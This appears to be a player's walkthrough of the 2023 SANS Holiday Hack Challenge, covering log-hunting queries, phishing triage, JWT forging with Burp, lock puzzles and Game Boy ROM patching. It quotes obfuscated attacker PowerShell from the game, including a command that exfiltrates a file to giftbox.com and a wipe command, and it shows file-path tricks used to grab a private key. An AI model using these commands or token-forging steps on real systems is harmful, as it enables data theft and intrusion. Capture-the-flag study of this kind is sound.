    ProcessEvents | where hostname == "Y1US-DESKTOP" | where process_commandline contains "enc"

`2023-12-24 16:07:47.0000000`

What was the name of the file the attacker copied from the fileshare? (This might require some additional decoding) 
 
`NaughtyNiceList.txt (its backwards)  `

`KCAndHh0LnRzaUxlY2lOeXRoZ3VhTlxwb3Rrc2VEXDpDIHR4dC50c2lMZWNpTnl0aGd1YU5cbGFjaXRpckNub2lzc2lNXCRjXGVyYWhzZWxpZmVsb1BodHJvTlxcIG1ldEkteXBvQyBjLSBleGUubGxlaHNyZXdvcCcgLXNwbGl0ICcnIHwgJXskX1swXX0pIC1qb2luICcn`

`( 'txt.tsiLeciNythguaN\potkseD\:C txt.tsiLeciNythguaN\lacitirCnoissiM\$c\erahselifeloPhtroN\\ metI-ypoC c- exe.llehsrewop' -split '' | %{$_[0]}) -join ''`


The attacker has likely exfiltrated data from the file share. What domain name was the data exfiltrated to?

`giftbox.com`

    C:\Windows\System32\powershell.exe -Nop -ExecutionPolicy bypass -enc W1N0UmlOZ106OkpvSW4oICcnLCBbQ2hhUltdXSgxMDAsIDExMSwgMTE5LCAxMTAsIDExOSwgMTA1LCAxMTYsIDEwNCwgMTE1LCA5NywgMTEwLCAxMTYsIDk3LCA0NiwgMTAxLCAxMjAsIDEwMSwgMzIsI DQ1LCAxMDEsIDEyMCwgMTAyLCAxMDUsIDEwOCwgMzIsIDY3LCA1OCwgOTIsIDkyLCA2OCwgMTAxLCAxMTUsIDEwNywgMTE2LCAxMTEsIDExMiwgOTIsIDkyLCA3OCwgOTcsIDExNywgMTAzLCAxMDQsIDExNiwgNzgsIDEwNSwgOTksIDEwMSwgNzYsIDEwNSwgMTE1LCAxMTYsIDQ2LCAxMDAsIDExMSwgOTksIDEyMCwgMzIsIDkyLCA5MiwgMTAzLCAxMDUsIDEwMiwgMTE2LCA5OCwgMTExLCAxMjAsIDQ2LCA5OSwgMTExLCAxMDksIDkyLCAxMDIsIDEwNSwgMTA4LCAxMDEpKXwmICgoZ3YgJypNRHIqJykuTmFtRVszLDExLDJdLWpvaU4=
    [StRiNg]::JoIn( '', [ChaR[]](100, 111, 119, 110, 119, 105, 116, 104, 115, 97, 110, 116, 97, 46, 101, 120, 101, 32, 45, 101, 120, 102, 105, 108, 32, 67, 58, 92, 92, 68, 101, 115, 107, 116, 111, 112, 92, 92, 78, 97, 117, 103, 104, 116, 78, 105, 99, 101, 76, 105, 115, 116, 46, 100, 111, 99, 120, 32, 92, 92, 103, 105, 102, 116, 98, 111, 120, 46, 99, 111, 109, 92, 102, 105, 108, 101))|& ((gv '*MDr*').NamE[3,11,2]-joiN
    
`C:\Desktop\NughtNiceList.docx [\\giftbox.com\file](file://giftbox.com/file)`


### Case 6

What is the name of the executable the attackers used in the final malicious command?  

`downwithsanta.exe`

    C:\Windows\System32\powershell.exe -Nop -ExecutionPolicy bypass -enc 
    QzpcV2luZG93c1xTeXN0ZW0zMlxkb3dud2l0aHNhbnRhLmV4ZSAtLXdpcGVhbGwgXFxcXE5vcnRoUG9sZWZpbGVzaGFyZVxcYyQ=

What was the command line flag used alongside this executable?  

`--wipeall`

    C:\Windows\System32\downwithsanta.exe --wipeall [\\\\NorthPolefileshare\\c$](file://northpolefileshare/c$)

### Last Case

Not really a case but we need this string to complete the challenge.

    print base64_decode_tostring('QmV3YXJlIHRoZSBDdWJlIHRoYXQgV29tYmxlcw==')

`“Beware the Cube that Wombles”`

## Phish Detection Agency

The phishing emails are:  

`Invitation to Research Grant Meeting` : Failed DMARC  
`Urgent IT Security Update` : Failed DMARC and DKIM  
`Procurement Process Improvements` : Failed DMARC and DKIM  
`Security Protocol Briefing `: Bad Domain  
`Public Relations Strategy Meet` : Bad Domain  
`Customer Feedback Analysus Meeting` : Failed DMARC and DKIM  
`Legal Team Expansion Strategy` : Failed DMARC  
`Networking Event Success Strategies` : Failed DMARC and DKIM  
`Compliance Training Schedule Announcement` : External Source  
`New Research Project kickoff` : Bad Domain  

## The Captain’s Comms

To complete The Captain’s Comms we are going to need to escalate multiple times with JSON Web Tokens.  
From the journal we know that we ultimately want to get to the role of GeeseIslandSuperChiefCommunicationsOfficer.  

BURP will make this possible.  

Head to Steampunk Island and Brass Bouy Port.  
We need to figure out the date, time, and frequency of the miscreants.  

When we start it does not appear we have access to anything. We can turn the speaker on and off and that is it. We need to get some tokens. Using the notes on the desk we know the following.  
1. The rMonitor.tok file is in the jwtDefault directory. This is the radio monitor token we will need this.  
2. There is a keys folder in the same directory, which contains the public key. capsPubKey.key.  
We have enough information to make some requests to see if we get anything.  

Start BURP and click the radio, take a GET /checkRole and send it to repeater.

![image](https://github.com/legacyboy/HH2023/assets/41591561/25d563b6-fa98-41f8-a5f4-1909c7c7bb07)

Alter it to see if we can get the rMonitor.tok file.

![image](https://github.com/legacyboy/HH2023/assets/41591561/c67bb62f-1e03-431b-b3ff-6ed6c447fbad)

There it is.

![image](https://github.com/legacyboy/HH2023/assets/41591561/a1eceb3c-5f60-4a92-977f-28b03b2fb15b)

`eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJISEMgMjAyMyBDYXB0YWluJ3MgQ29tbXMiLCJpYXQiOjE2OTk0ODU3OTUuMzQwMzMyNywiZXhwIjoxODA5OTM3Mzk1LjM0MDMzMjcsImF1ZCI6IkhvbGlkYXkgSGFjayAyMDIzIiwicm9sZSI6InJhZGlvTW9uaXRvciJ9.f_z24CMLim2JDKf8KP_PsJmMg3l_V9OzEwK1E_IBE9rrIGRVBZjqGpvTqAQQSesJD82LhK2h8dCcvUcF7awiAPpgZpcfM5jdkXR7DAKzaHAV0OwTRS6x_Uuo6tqGMu4XZVjGzTvba-eMGTHXyfekvtZr8uLLhvNxoarCrDLiwZ_cKLViRojGuRIhGAQCpumw6NTyLuUYovy_iymNfe7pqsXQNL_iyoUwWxfWcfwch7eGmf2mBrdEiTB6LZJ1ar0FONfrLGX19TV25Qy8auNWQIn6jczWM9WcZbuOIfOvlvKhyVWbPdAK3zB7OOm-DbWm1aFNYKr6JIRDLobPfiqhKg`

Let’s see if we can get the capsPubKey.key while we are here, he said it was in a `keys` folder in the same directory.

![image](https://github.com/legacyboy/HH2023/assets/41591561/d4244031-7677-42b5-9d0d-4954efd61508)

Got that too.

    -----BEGIN PUBLIC KEY-----
    MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAsJZuLJVB4EftUOQN1Auw
    VzJyr1Ma4xFo6EsEzrkprnQcdgwz2iMM76IEiH8FlgKZG1U0RU4N3suI24NJsb5w
    J327IYXAuOLBLzIN65nQhJ9wBPR7Wd4Eoo2wJP2m2HKwkW5Yadj6T2YgwZLmod3q
    n6JlhN03DOk1biNuLDyWao+MPmg2RcxDR2PRnfBartzw0HPB1yC2Sp33eDGkpIXa
    cx/lGVHFVxE1ptXP+asOAzK1wEezyDjyUxZcMMmV0VibzeXbxsXYvV3knScr2WYO
    qZ5ssa4Rah9sWnm0CKG638/lVD9kwbvcO2lMlUeTp7vwOTXEGyadpB0WsuIKuPH6
    uQIDAQAB
    -----END PUBLIC KEY-----


Using the rMontor.tok we should be able to get the radio to work now.  
Turn intercept on, and then click on the radio.  
When you see /checkRole, replace justWatchThisRole’s value in the cooking and the Bearer token with the rMonitor we got.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/cbcd40a9-bf01-44f7-9dbe-c80f2817763e)

Then forward it and you can turn off intercept now.  
We can now see the radio.  Try to click something.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/dbd9e3db-0755-4e22-bbff-1800a75ea683)

And that did not work.

![image](https://github.com/legacyboy/HH2023/assets/41591561/fea54fb4-0404-4633-8eb2-18e487a7d11b)

We need another token. The monitor token was easy to get, let’s try the same method for the decoder token.  Make sure to use the monitor token when you make this request.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/2db3f031-ba15-476f-83bf-e398790a3cb6)

Now try it again with our new token.

`eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJISEMgMjAyMyBDYXB0YWluJ3MgQ29tbXMiLCJpYXQiOjE2OTk0ODU3OTUuMzQwMzMyNywiZXhwIjoxODA5OTM3Mzk1LjM0MDMzMjcsImF1ZCI6IkhvbGlkYXkgSGFjayAyMDIzIiwicm9sZSI6InJhZGlvRGVjb2RlciJ9.cnNu6EjIDBrq8PbMlQNF7GzTqtOOLO0Q2zAKBRuza9bHMZGFx0pOmeCy2Ltv7NUPv1yT9NZ-WapQ1-GNcw011Ssbxz0yQO3Mh2Tt3rS65dmb5cmYIZc0pol-imtclWh5s1OTGUtqSjbeeZ2QAMUFx3Ad93gR20pKpjmoeG_Iec4JHLTJVEksogowOouGyDxNAagIICSpe61F3MY1qTibOLSbq3UVfiIJS4XvGJwqbYfLdbhc-FvHWBUbHhAzIgTIyx6kfONOH9JBo2RRQKvN-0K37aJRTqbq99mS4P9PEVs0-YIIufUxJGIW0TdMNuVO3or6bIeVH6CjexIl14w6fg`

![image](https://github.com/legacyboy/HH2023/assets/41591561/6f267714-84ba-4dd8-bd60-f71d32ab3639)

The first bump on the radio will display a message.

![image](https://github.com/legacyboy/HH2023/assets/41591561/6cb39ebe-5cde-4a5d-8c61-c91ac4ae1a17)

We now have a path to get the private key.  
The second bump on the radio plays a numbers station.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/3d2031ca-da18-4058-b12f-0b32c4e3f336)

I am not sure what 88232 is but 12249 and 16009 look like a date and time with the 9 as a terminator.  
December 24th at 4PM  

The last bump on the radio plays a fax, that contains the radio frequency that we need.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/55e12144-338e-48a5-9af9-13f122903f9c)

We can get the captain’s private key now.  We know that he has a folder called keys, so it is reasonable to assume that he has the private key in the same folder but in his super-duper secret folder.  

    GET /jwtDefault/keys/TH3CAPSPR1V4T3F0LD3R/capsPrivKey.key HTTP/2

Go back to repeater and let’s try that.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/6be1dd5b-5c81-4a04-aed2-0eea71b9684d)

Got it.  We have no sight of the GeeseIslandsSuperChiefCommunicationsOfficer role token anywhere.  But we do have his private and public key. We can just make our own.  
Head to jwt.io and copy the radioDecoder key we have to it.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/d2de2819-ef3b-46a1-b1ad-a90f55ff23a0)

This should be pretty simple; we have the public and private key and we know what role we need.

![image](https://github.com/legacyboy/HH2023/assets/41591561/6dac34bc-92bf-4348-bc1f-16345e41cf46)

There is our brand new shiny GeeseIslandSuperChiefCommunicationsOffice token.  
Go back to BURP and we can do this one last time. Turn on intercept and click on the transmitter.  
Then copy your new key in.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/b7c71b11-dfca-4d8b-acd3-b95c4ddb69bb)

![image](https://github.com/legacyboy/HH2023/assets/41591561/8dfe331d-ebd5-454c-8ce9-ecf66e21ab84)

We have the date, Christmas eve (`1224`) obviously. The time 16:00 but we want to subtract 4 so `1200` and the frequency `10426`.

![image](https://github.com/legacyboy/HH2023/assets/41591561/954d28ee-aab7-4815-b88f-a79c39d47847)

## Luggage Lock Decode

The lock needs varying levels of pressure as you are spinning the mechanism.  This works much faster with a real lock; you can feel them falling into place as you are turning them.  
In this case spacebar will provide the pressure, there are 4 or 5 levels of it.  Turn each wheel at various levels of pressure until they are in place.  If the wheels will not turn at all you have too much pressure.  

My initial lock was 8082, but it changes. So, work at it.  


## Faster Lock Combination

I cannot explain this better than the video provided, but I sure will try to.  

    https://www.youtube.com/watch?v=27rE5ZvWLU0

First, we need to locate the sticky number. We want mild pressure and turn the dial until you get the bump. In the game it will turn very slowly past that number and remember not too much tenson.  

Mine is currently 18, also this gets scrambled every time so do not be like me and come back later and work off your previous work. It will make you sad.  

Next is the guess numbers, we want heavy tenson and we are looking for a half number.  
This time the first half number I found was 4.5 and 5.5 so guess 1 is 5.  
The second I found was 5.5 to 6.5 so guess 2 is 6 (I am not sure about this but let’s see).  

    Sticky = 18
    Guess 1 = 5
    Guess 2 = 6

    First digit = 18 + 5 = 23

Finding the 3rd digit.  
23 / 4 remainder is 3. If its not 0, 1, 2 or 3 something is wrong.  

Next, we need to calculate off our guess numbers, write both out and add 10 three times.  

    5 15 25 35  
    6 16 26 36  

Divide each number by 4 and look for a matching remainder, in our case 3.  
In this case only 15/4 and 35/4 have a remainder of 3. We can see which it is, we need to go to each and put heavy pressure on and see which is looser.  
15 is, 35 was very tight.  

We are now at.

    First digit = 23
    Second digit = ?
    Third digit = 15

Finding the second digit, create two rows. The first row will start as remainder plus 2, then add 8 four times.   
The second row will start as remainder plus 2 plus 4. Or just add 4 to the first row.  

    5 13 21 29 37
    9 17 25 34 1

We can eliminate a couple of those, our second number must be more than 2 away from the third number. So that leaves us with the possibility of: (13 and 17 are no good).  

    5, 21, 29, 37, 9, 25, 34, 1

Now we just need to test them out.  
Our first combo did it.  

    23, 5, 15.

![image](https://github.com/legacyboy/HH2023/assets/41591561/d4dfdd11-0435-4020-961b-32770bb19e10)


## Game Cartridges VOL 1

Island: Misfit Island  
Location: Tarnished Trove  

Volume 1 requires no magic, and you can play it in the browser.  Just move the bricks to complete the QR code.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/60caa164-9c5a-4688-b057-5df04def07ca)

Then visit the URL.  
You should never scan strange QR codes, ew.  Who knows where they have been.

    http://8bitelf.com


## Game Cartridges VOL 2

Island: Pixel Island  
Location: Driftbit Grotto.  

Volume 2 is tricky.  

The NPC’s will talk about a second version of VOL 2.  You can search everywhere like I did, and you will not find it.  As a side note, looking for the cartridges you can tell which areas will have one by looking at what assets are loading when you enter a map.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/a0bed296-3cd7-47c7-8c3d-93afed07122d)

If the sfx/gameboy_detector.mp3 is there, you have something to find.  

Version 2 is not in the game, but if you watch the traffic in the browser when playing VOL2 V1 you might see something worth trying.


![image](https://github.com/legacyboy/HH2023/assets/41591561/5ec784fe-195f-4859-97f0-788093462632)

    https://gamegosling.com/vol2-akHB27gg6pN0/rom/game1.gb

Fetch `https://gamegosling.com/vol2-akHB27gg6pN0/rom/game0.gb` and we now have the second version of VOL 2.

You will need a local emulator to play the gb, I recommend SAMEBOY since it has a built-in debugger.  
We also need a tool to do a compare between the two. I used HxD.  
Between the two games the only visual differences I found was 0 you walk up and 1 you walk down. I took the differences from 1 and moved them to 0.  

Doing a diff between Ver 1 and Ver 2 there is 12 bytes that differ.  
I opened a hex editor and started moving the changes over 1 byte at a time.  

Updating `16A84` then opening the game made a portal appear in the game!  
    16A84 03 -> 0B

![image](https://github.com/legacyboy/HH2023/assets/41591561/7fc9cf6f-147d-4580-ac30-20e7cbc917b8)

After the portal this is an elfi-ball and a radio. Listening to the radio you will hear a Morse code message.    
Record it, and you can find a site online to do the translation for you. SAMEBOY can record it for you.    

![image](https://github.com/legacyboy/HH2023/assets/41591561/d710447b-4613-476a-9c70-e7ffbdb555dc)

I wonder what message we could have for Elf the Dwarf?

![image](https://github.com/legacyboy/HH2023/assets/41591561/abf11da4-25fe-43be-b6a3-b6567a180323)

`GL0RY `  
( that is a 0 not an O )

## Game Cartridges VOL 3

Island: Steampunk Island  
Location: Rusty Quay  

For volume 3 I did not attack the game directly. Most emulators have the ability to take SAV states of the game so you can revert back to it at any time.  

Initially I was looking for the entire coin count stored together, 745. But each is stored in its own location.  Also, there is two for each, one is the actual value, the second is what is displayed on the gui.  

This was the same process as comparing VOL2 Ver1 and Ver2. We just needed to compare the two SAV files and look for the values to change, we can be more specific this time.  If the score when from 200 to 201 we are looking for a 0 that changed to a 1. 210 to 220, again a 1 that changed to a 2 and for 220 to 320 a 2 that changed to a 3.  Lucky for us there is some coins worth 1, 10 and 100.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/bd93dbe1-46c8-417e-adad-5e760fdf8e03)

I am not sure how universal this will be, but I found the score at the following offsets.

    1100E
    11008
    1100A

There is a tricky jump you will need to land near the end of the last screen, but we do know how to take save states, use that. Tom is on the other side of the door.

![image](https://github.com/legacyboy/HH2023/assets/41591561/c7ec2fe7-92ea-4af9-b4dc-8e5a42935c2b)

Talk to Tom then the strange ball in the corner and you will receive much….

![image](https://github.com/legacyboy/HH2023/assets/41591561/9381b339-1cd7-4bf1-82ab-ce5a6e2fb115)

Oh, and a flag.

![image](https://github.com/legacyboy/HH2023/assets/41591561/f5d33b16-9a50-4386-96c3-b2ef57eefa36)


## BONUS! Fishing Guide / BONUS! Fishing Mastery

Fishing can be done manually, which is fine for catching the first 20 fish.  
But for Mastery we need to catch all of them.

We do have a hint about using web sockets, but to what?  If you start a new session from login and monitor the traffic, you will see the following activities.  

    Login to wss://2023.holidayhackchallenge.com/ws

`login_msg = {"type":"WS_LOGIN","usernameOrEmail":"email","password":"Password"}`

Then we send set sail.

`{"type": "setSail"}`

After we set sail, we will get a response back from the server with our dockslip. We need this value to connect to a new websockets.

`new_ws.connect("wss://2023.holidayhackchallenge.com/sail?dockSlip="+dockslip)`

Now that we are connected, we are ready to start fishing.  Which is an easy process. Send the word ‘cast’.  

`new_ws.send('cast')`

Now we can sit a loop and wait for a ontheline message, there will be lots of traffic coming back from the server I used a regex to look for it.  I think it would have been nice to track what I was catching but I just kept reeling them in and re-casting.  I came back after sleeping and was going to implement that and I had caught all of the fish.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/cbc140c7-4bfb-4a2c-954e-213433df321d)

Automation of the fishing is not enough; the fish are scrambled everywhere and not all the fish can be found everywhere.  During my information gathering I found this:

![image](https://github.com/legacyboy/HH2023/assets/41591561/5d16fe02-469e-418c-bf2a-29c107d03165)

Which takes you to `https://2023.holidayhackchallenge.com/sea/fishdensityref.html` and this page.

    https://2023.holidayhackchallenge.com/sea/fishdensityref.html


![image](https://github.com/legacyboy/HH2023/assets/41591561/0630b57c-721e-4ba5-a96f-1414a095aee7)
![image](https://github.com/legacyboy/HH2023/assets/41591561/146579e5-9d44-4aa8-9b05-f1da2d0c4d6c)

We have 171 fish to catch, but if you look at the maps one is in a very specific spot.

![image](https://github.com/legacyboy/HH2023/assets/41591561/fbe77a05-0a8b-45d1-9712-98ae98729513)

I was able to download the mini map and overlay the two in gimp.

![image](https://github.com/legacyboy/HH2023/assets/41591561/e3c3dbfb-885d-4fd3-8373-8ea77ca4278d)

That is where I sailed to run my script and we gotta catch ‘em all including:

![image](https://github.com/legacyboy/HH2023/assets/41591561/8d703516-800f-4927-8c81-d2c289b4ffe3)

Fin.



